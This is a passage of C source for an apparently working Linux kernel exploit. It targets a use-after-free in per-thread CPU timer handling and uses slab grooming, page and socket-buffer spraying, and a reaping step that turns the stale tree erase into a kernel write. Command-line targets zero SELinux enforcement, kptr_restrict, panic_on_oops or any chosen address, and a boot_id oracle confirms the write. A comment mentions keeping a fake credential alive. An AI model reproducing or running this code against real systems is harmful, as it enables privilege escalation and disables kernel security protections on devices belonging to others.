    for (int i = 0; i < a->n && i < REUSE_MAX; i++) {
        ev.sigev_value.sival_int = i;
        if (timer_create(CLOCK_THREAD_CPUTIME_ID, &ev, &g_rt[i]) != 0) {
            logf_("  [!] reuse timer_create[%d]: %d\n", i, errno);
            break;
        }
        memset(&its, 0, sizeof(its));
        its.it_value.tv_nsec = (long)a->ms * 1000000L;
        if (timer_settime(g_rt[i], 0, &its, NULL) != 0) {
            logf_("  [!] reuse timer_settime[%d]: %d\n", i, errno);
            break;
        }
        made++;
    }
    logf_("  reuse: %d per-thread CPU timers armed (reused slot hopefully)\n",
          made);
    g_rt_ready = 1;

    while (!g_rt_burn)
        sched_yield();

    /* ---- the discriminating step -------------------------------------
     * The stale erase has already run: it did
     *     ((struct cpu_timer *)node)->head = NULL;
     *     node->pc = node;                 (RB_CLEAR_NODE)
     * on whichever of our timers reused the victim slot, while that node
     * is still this thread's tqhead->rb_root.  Inserting another node now
     * makes timerqueue_add() walk from that self-referencing root, so a
     * corrupted tree either loops forever here (the syscall never returns)
     * or trips a BUG/WARN.  A clean return means no structural damage.
     * ---------------------------------------------------------------- */
    {
        struct sigevent ev2;
        struct itimerspec its2;
        memset(&ev2, 0, sizeof(ev2));
        ev2.sigev_notify = SIGEV_SIGNAL;
        ev2.sigev_signo = SIGRTMIN + 2;
        ev2.sigev_value.sival_int = REUSE_MAX - 1;
        if (timer_create(CLOCK_THREAD_CPUTIME_ID, &ev2, &g_rt_extra) == 0) {
            memset(&its2, 0, sizeof(its2));
            its2.it_value.tv_nsec = 2000000L;
            g_inject_rc = timer_settime(g_rt_extra, 0, &its2, NULL);
            g_inject_errno = errno;
        } else {
            g_inject_rc = -1;
            g_inject_errno = errno;
        }
        /* also re-arm an existing node: timerqueue_del + timerqueue_add */
        if (g_rt[0]) {
            struct itimerspec its3;
            memset(&its3, 0, sizeof(its3));
            its3.it_value.tv_nsec = 4000000L;
            timer_settime(g_rt[0], 0, &its3, NULL);
        }
        g_inject_done = 1;
    }

    /* burn our own CPU time so the timers actually expire */
    clock_gettime(CLOCK_MONOTONIC, &t0);
    for (;;) {
        volatile unsigned long x = 0;
        for (int i = 0; i < 200000; i++)
            x += (unsigned long)i;
        clock_gettime(CLOCK_MONOTONIC, &t1);
        if ((t1.tv_sec - t0.tv_sec) * 1000 +
            (t1.tv_nsec - t0.tv_nsec) / 1000000 > 1500)
            break;
    }
    return NULL;
}

/* ---------------- one round ---------------- */
struct round_cfg {
    uint64_t target;   /* address the payload points rb_erase() at */
    uint64_t value;    /* unused: the written value is node->pc, always 0 here */
    int prefill;
    int spray;
    int rcu_wait_ms;
    int keep_zombie_on_miss;
    int dry;           /* trigger only: no drain, no spray, no reclaim window */
    int norefill;      /* skip the slab-deactivation burst */
    int refill;        /* objects in the deactivation burst */
    int stages;        /* spray stages (interleaved with stage_ms sleeps) */
    int stage_ms;
    int skb_socks;     /* AF_UNIX socketpairs per stage */
    int skb_per;       /* datagrams per socket */
    int skb_only;      /* skip the (ineffective) anon-page spray */
    int pushers;       /* timers allocated after the victim to fill its slab */
    int demo_reuse;    /* route 1: reuse the freed slot in place and observe */
    int reuse_n;
    int reuse_ms;
};

/* returns 1 = write performed, 0 = trigger missed (retryable), -1 = fatal */
static int run_round(const struct round_cfg *cfg, int idx)
{
    int c2p[2], p2c[2];
    pid_t c;
    pid_t hpid = -1;
    char tag = 0;
    siginfo_t si;
    int st;

    if (pipe(c2p) || pipe(p2c))
        return -1;
    c = fork();
    if (c < 0)
        return -1;
    if (c == 0) {
        close(c2p[0]);
        close(p2c[1]);
        g_fd_to_parent = c2p[1];
        g_fd_from_parent = p2c[0];
        prctl(PR_SET_PDEATHSIG, SIGKILL);
        child_main();
        _exit(0);
    }
    close(c2p[1]);
    close(p2c[0]);

    g_target_tgid = c;
    g_etid = 0;
    g_killed = 0;

    {
        int nvma = -1;

        if (read_all(c2p[0], &nvma, sizeof(nvma)) != 0 || nvma < 0) {
            logf_("round%d: child VMA setup failed (%d)\n", idx, nvma);
            kill(c, SIGKILL);
            waitpid(c, NULL, 0);
            close(c2p[0]);
            close(p2c[1]);
            return 0;
        }
        /* the child is parked right before timer_create(): fill the cache now
         * so the victim lands in a slab made only of our objects */
        prefill_on_cpu5(cfg->prefill);

        if (read_all(c2p[0], &g_etid, sizeof(g_etid)) != 0 || g_etid <= 0) {
            logf_("round%d: no etid from child\n", idx);
            kill(c, SIGKILL);
            waitpid(c, NULL, 0);
            close(c2p[0]);
            close(p2c[1]);
            return 0;
        }
        /* let the child arm its per-thread CPU timer */
        tag = 'P';
        write_all(p2c[1], &tag, 1);
        if (read_all(c2p[0], &tag, 1) != 0 || tag != 'T') {
            logf_("round%d: child did not arm the timer (tag=%d, vma=%d, etid=%d)\n",
                  idx, tag, nvma, g_etid);
            kill(c, SIGKILL);
            waitpid(c, NULL, 0);
            close(c2p[0]);
            close(p2c[1]);
            return 0;
        }
        if (idx == 0)
            logf_("round%d: %d VMAs fragmented, etid=%d, helpers up\n", idx, nvma,
                  g_etid);
        /* the victim k_itimer is armed: fill its slab and push the active slab
         * away from it (see push_thread) */
        if (cfg->pushers)
            logf_("round%d: %d pushers\n", idx, push_timers(cfg->pushers));
    }

    g_killer_run = 1;
    if (pthread_create(&g_killer_th, NULL, killer_fn, NULL) != 0)
        return -1;

    /* release B into execve() */
    tag = 'G';
    write_all(p2c[1], &tag, 1);

    /* wait for the zombie *without* reaping it: release_task() must not run
     * before the reclaim is in place. */
    memset(&si, 0, sizeof(si));
    for (;;) {
        if (waitid(P_PID, (id_t)c, &si, WEXITED | WNOWAIT) == 0)
            break;
        if (errno != EINTR)
            break;
    }

    g_killer_run = 0;
    pthread_join(g_killer_th, NULL);
    g_ham_stop = 1;   /* shared with the lockers/hammer of this round */

    if (si.si_code != CLD_KILLED) {
        /* exec went through (CLD_EXITED) or died some other way: no stale node */
        logf_("round%d: no stale node (code=%d status=%d)\n", idx, si.si_code,
              si.si_status);
        waitpid(c, &st, 0);
        close(c2p[0]);
        close(p2c[1]);
        return 0;
    }

    {
        char e = 0;
        int fl = fcntl(c2p[0], F_GETFL, 0);
        fcntl(c2p[0], F_SETFL, fl | O_NONBLOCK);
        if (read(c2p[0], &e, 1) == 1 && e == 'E') {
            logf_("round%d: execve failed before de_thread -> no stale node\n",
                  idx);
            waitpid(c, &st, 0);
            close(c2p[0]);
            close(p2c[1]);
            return 0;
        }
        fcntl(c2p[0], F_SETFL, fl);
    }

    logf_("round%d: zombie held (killed)\n", idx);

    if (cfg->demo_reuse) {
        struct sigaction sa;
        pthread_t th;
        struct reuse_arg ra;
        int total = 0, missing = 0, dup = 0;

        memset(&sa, 0, sizeof(sa));
        sa.sa_flags = SA_SIGINFO;
        sa.sa_sigaction = rt_handler;
        sigemptyset(&sa.sa_mask);
        sigaction(SIGRTMIN + 2, &sa, NULL);

        /* let k_itimer_rcu_free() put the victim slot back on the freelist */
        usleep(250000);

        ra.n = cfg->reuse_n;
        ra.ms = cfg->reuse_ms;
        if (pthread_create(&th, NULL, reuse_thread, &ra) != 0) {
            logf_("  [!] reuse thread failed\n");
            waitpid(c, &st, 0);
            return 2;
        }
        while (!g_rt_ready)
            sched_yield();

        /* reap -> release_task -> cleanup_timerqueue() erases the stale node,
         * which is now a live node of the reuse thread's tree */
        logf_("round%d: reaping (erase fires on a live node)\n", idx);
        waitpid(c, &st, 0);

        g_rt_burn = 1;
        for (int w = 0; w < 300 && !g_inject_done; w++)
            usleep(10000);           /* 3 s deadline */
        if (!g_inject_done) {
            logf_("round%d: [+] HUNG: timer_settime never returned after the "
                  "erase -> tqhead is corrupted (UAF demonstrated)\n", idx);
            fflush(stderr);
            return 2;
        }
        logf_("round%d: post-erase insert returned rc=%d errno=%d -> %s\n", idx,
              g_inject_rc, g_inject_rc ? g_inject_errno : 0,
              g_inject_rc ? "insert REJECTED (tree inconsistent)"
                          : "insert OK, no structural damage");
        usleep(1500000);             /* let expiries walk the tree */

        for (int i = 0; i < cfg->reuse_n && i < REUSE_MAX; i++) {
            total += (int)g_rt_seen[i];
            if (g_rt_seen[i] == 0)
                missing++;
            else if (g_rt_seen[i] > 1)
                dup++;
        }
        logf_("round%d: signals total=%d missing=%d duplicated=%d\n", idx,
              total, missing, dup);
        logf_("round%d: %s\n", idx,
              (missing || dup) ? "[+] CORRUPTION OBSERVED (UAF reproduced)"
                               : "[-] all timers fired exactly once");
        /* the reuse thread's tqhead is now the interesting thing: exit so the
         * kernel walks it (a WARN here panics the device if panic_on_warn) */
        logf_("round%d: exiting to make the kernel walk the corrupted tree\n",
              idx);
        fflush(stderr);
        return 2;
    }

    if (cfg->dry) {
        /* Trigger validation only.  Reaping here is safe *because* the page was
         * never released: the stale node still sits in a live slab, so the
         * erase is the harmless pc==1 / parent==NULL path. */
        waitpid(c, &st, 0);
        logf_("round%d: dry reap done (no drain, no spray)\n", idx);
        close(c2p[0]);
        close(p2c[1]);
        return 0;
    }

    if (g_verbose)
        dump_slab("zombie");

    /* The victim slab only reaches the buddy allocator once *both* hold:
     *   - k_itimer_rcu_free() has run (call_rcu from exit_itimers/do_exit), and
     *   - every other object of that slab (our prefill) is freed.
     * The relative order of those two events is not deterministic, and SLUB
     * only discards a slab whose inuse drops to 0 *during a free*.  So: free,
     * wait, spray, wait, spray... and only then reap. */
    /* Everything below runs on the victim's CPU: the k_itimer frees are
     * RCU-deferred, so the order-1 slab drops to the buddy/pcp lists at an
     * unpredictable moment -- and pcp pages are per-CPU, so freeing and
     * faulting on the same CPU is what lets our faults actually take it. */
    pin_cpu(5);

    free_prefill();
    free_pushers();
    if (g_verbose)
        dump_slab("after-drain");
    wait_drain(100, 2000);

    if (!cfg->norefill) {
        refill_free_on_cpu5(cfg->refill);
        if (g_verbose)
            dump_slab("after-refill");
    }

    /* continuous spray: any page the allocator releases during this window is
     * very likely to be handed straight back to the next fault */
    int n = 0, per = cfg->spray / (cfg->stages ? cfg->stages : 1);
    if (per < 1)
        per = 1;
    for (int stage = 0; stage < cfg->stages; stage++) {
        skb_spray(cfg->target, cfg->skb_socks, cfg->skb_per);
        if (!cfg->skb_only)
            n = spray_pages(cfg->target, per);
        usleep((useconds_t)cfg->stage_ms * 1000);
    }
    usleep((useconds_t)cfg->rcu_wait_ms * 1000);
    skb_spray(cfg->target, cfg->skb_socks, cfg->skb_per);
    if (!cfg->skb_only)
        n = spray_pages(cfg->target, per);
    logf_("round%d: sprayed %d pages total\n", idx, n);
    if (g_verbose)
        dump_slab("after-spray");

    /* 4. release_task(victim) -> cleanup_timerqueue() -> rb_erase() */
    waitpid(c, &st, 0);
    logf_("round%d: reaped, write fired\n", idx);

    close(c2p[0]);
    close(p2c[1]);
    return 1;
}

/* ---------------- main ---------------- */
static void usage(void)
{
    fprintf(stderr,
        "t98260 --slide HEX --target WHAT [options]\n"
        "  --target bootid            zero sysctl_bootid[0..7]  (oracle)\n"
        "  --target panic             zero panic_on_oops+panic_timeout\n"
        "  --target kptr              zero kptr_restrict\n"
        "  --target enforcing         zero selinux_state.enforcing word\n"
        "  --target addr:0xADDR       zero that absolute address\n"
        "  --rounds N     (default 6)\n"
        "  --prefill N    (default 2048)\n"
        "  --spray N      (default %d)\n"
        "  --rcu MS       (default 25)\n"
        "  --execed       (internal)\n", SPRAY_PAGES);
}

int main(int argc, char **argv)
{
    uint64_t target = 0;
    struct round_cfg cfg;
    int rounds = 6;
    const char *tw = NULL;
    char before[64], after[64];

    cfg.target = 0;
    cfg.value = 0;
    cfg.prefill = 2048;
    cfg.spray = SPRAY_PAGES;
    cfg.rcu_wait_ms = 25;
    cfg.keep_zombie_on_miss = 1;
    cfg.dry = 0;
    cfg.norefill = 0;
    cfg.refill = 3 * TIMER_OBJS_PER_SLAB;
    cfg.stages = 30;
    cfg.stage_ms = 20;
    cfg.skb_socks = 8;
    cfg.skb_per = 40;
    cfg.skb_only = 0;
    cfg.pushers = 29;
    cfg.demo_reuse = 0;
    cfg.reuse_n = 8;
    cfg.reuse_ms = 3;

    if (argc > 1 && strcmp(argv[1], "--execed") == 0)
        _exit(0);

    for (int i = 1; i < argc; i++) {
        if (!strcmp(argv[i], "--slide") && i + 1 < argc)
            g_slide = strtoull(argv[++i], NULL, 0);
        else if (!strncmp(argv[i], "--target", 8) && i + 1 < argc)
            tw = argv[++i];
        else if (!strcmp(argv[i], "--rounds") && i + 1 < argc)
            rounds = atoi(argv[++i]);
        else if (!strcmp(argv[i], "--prefill") && i + 1 < argc)
            cfg.prefill = atoi(argv[++i]);
        else if (!strcmp(argv[i], "--spray") && i + 1 < argc)
            cfg.spray = atoi(argv[++i]);
        else if (!strcmp(argv[i], "--rcu") && i + 1 < argc)
            cfg.rcu_wait_ms = atoi(argv[++i]);
        else if (!strcmp(argv[i], "--dry"))
            cfg.dry = 1;
        else if (!strcmp(argv[i], "--norefill"))
            cfg.norefill = 1;
        else if (!strcmp(argv[i], "--refill") && i + 1 < argc)
            cfg.refill = atoi(argv[++i]);
        else if (!strcmp(argv[i], "--stages") && i + 1 < argc)
            cfg.stages = atoi(argv[++i]);
        else if (!strcmp(argv[i], "--stage-ms") && i + 1 < argc)
            cfg.stage_ms = atoi(argv[++i]);
        else if (!strcmp(argv[i], "--skb-socks") && i + 1 < argc)
            cfg.skb_socks = atoi(argv[++i]);
        else if (!strcmp(argv[i], "--skb-per") && i + 1 < argc)
            cfg.skb_per = atoi(argv[++i]);
        else if (!strcmp(argv[i], "--skb-only"))
            cfg.skb_only = 1;
        else if (!strcmp(argv[i], "--demo-reuse"))
            cfg.demo_reuse = 1;
        else if (!strcmp(argv[i], "--reuse-n") && i + 1 < argc)
            cfg.reuse_n = atoi(argv[++i]);
        else if (!strcmp(argv[i], "--reuse-ms") && i + 1 < argc)
            cfg.reuse_ms = atoi(argv[++i]);
        else if (!strcmp(argv[i], "--pushers") && i + 1 < argc)
            cfg.pushers = atoi(argv[++i]);
        else if (!strcmp(argv[i], "--poison"))
            g_poison = 0xdead000000001000ULL;
        else if (!strcmp(argv[i], "--gdelay") && i + 1 < argc)
            g_kill_delay_us = atoi(argv[++i]);
        else if (!strcmp(argv[i], "--vmavec") && i + 1 < argc)
            g_vma_count = atoi(argv[++i]);
        else if (!strcmp(argv[i], "--value") && i + 1 < argc)
            cfg.value = strtoull(argv[++i], NULL, 0);
        else if (!strcmp(argv[i], "-q"))
            g_verbose = 0;
        else {
            usage();
            return 2;
        }
    }

    if (!g_slide) {
        fprintf(stderr, "need --slide (solve it with _work/dev/perfips + "
                        "_work/py/solve_slide4.py)\n");
        return 2;
    }

    if (tw) {
        if (!strcmp(tw, "bootid"))
            target = KERN_TEXT + g_slide + OFF_SYSCTL_BOOTID;
        else if (!strcmp(tw, "panic"))
            target = KERN_TEXT + g_slide + OFF_PANIC_ON_OOPS;  /* +0x1c too */
        else if (!strcmp(tw, "kptr"))
            target = KERN_TEXT + g_slide + OFF_KPTR_RESTRICT;
        else if (!strcmp(tw, "enforcing"))
            target = KERN_TEXT + g_slide + OFF_SELINUX_STATE;
        else if (!strncmp(tw, "addr:", 5))
            target = strtoull(tw + 5, NULL, 0);
        else {
            fprintf(stderr, "unknown --target %s\n", tw);
            usage();
            return 2;
        }
    }
    if (!target && !cfg.dry && !cfg.demo_reuse) {
        usage();
        return 2;
    }

    setvbuf(stdout, NULL, _IONBF, 0);
    {
        /* one page shared across fork() and the CLONE_VM helpers */
        void *sh = mmap(NULL, PAGE, PROT_READ | PROT_WRITE,
                        MAP_SHARED | MAP_ANONYMOUS, -1, 0);
        if (sh == MAP_FAILED) {
            fprintf(stderr, "shared page: %d\n", errno);
            return 2;
        }
        g_ham = sh;
        g_ham_stop = 0;
    }
    prctl(PR_SET_THP_DISABLE, 1, 0, 0, 0);
    /* keep the process resident: we hold many pages/threads */
    {
        struct rlimit rl = { RLIM_INFINITY, RLIM_INFINITY };
        setrlimit(RLIMIT_MEMLOCK, &rl);
        setrlimit(RLIMIT_NOFILE, &rl);
        setrlimit(RLIMIT_NPROC, &rl);
    }

    cfg.target = target;

    read_bootid(before, sizeof(before));
    logf_("slide=%#llx target=%#llx spray=%d prefill=%d rcu=%dms\n",
          g_slide, target, cfg.spray, cfg.prefill, cfg.rcu_wait_ms);
    logf_("boot_id before: %s", before);

    int done = 0;
    for (int r = 0; r < rounds && !done; r++) {
        done = run_round(&cfg, r);
        if (!done) {
            /* a miss leaves the cache dirty; shape it again next round */
            free_prefill();
            churn_timers(CHURN);
            usleep(20000);
        }
    }
    free_prefill();

    read_bootid(after, sizeof(after));
    logf_("boot_id after : %s", after);
    if (strcmp(before, after) != 0)
        logf_("[+] ORACLE CHANGED -- the write landed\n");
    else
        logf_("[-] oracle unchanged (miss, or the value/offset is wrong)\n");

    /* keep the spray alive for a little while: a fake cred must outlive us */
    if (done)
        sleep(30);
    return done ? 0 : 1;
}
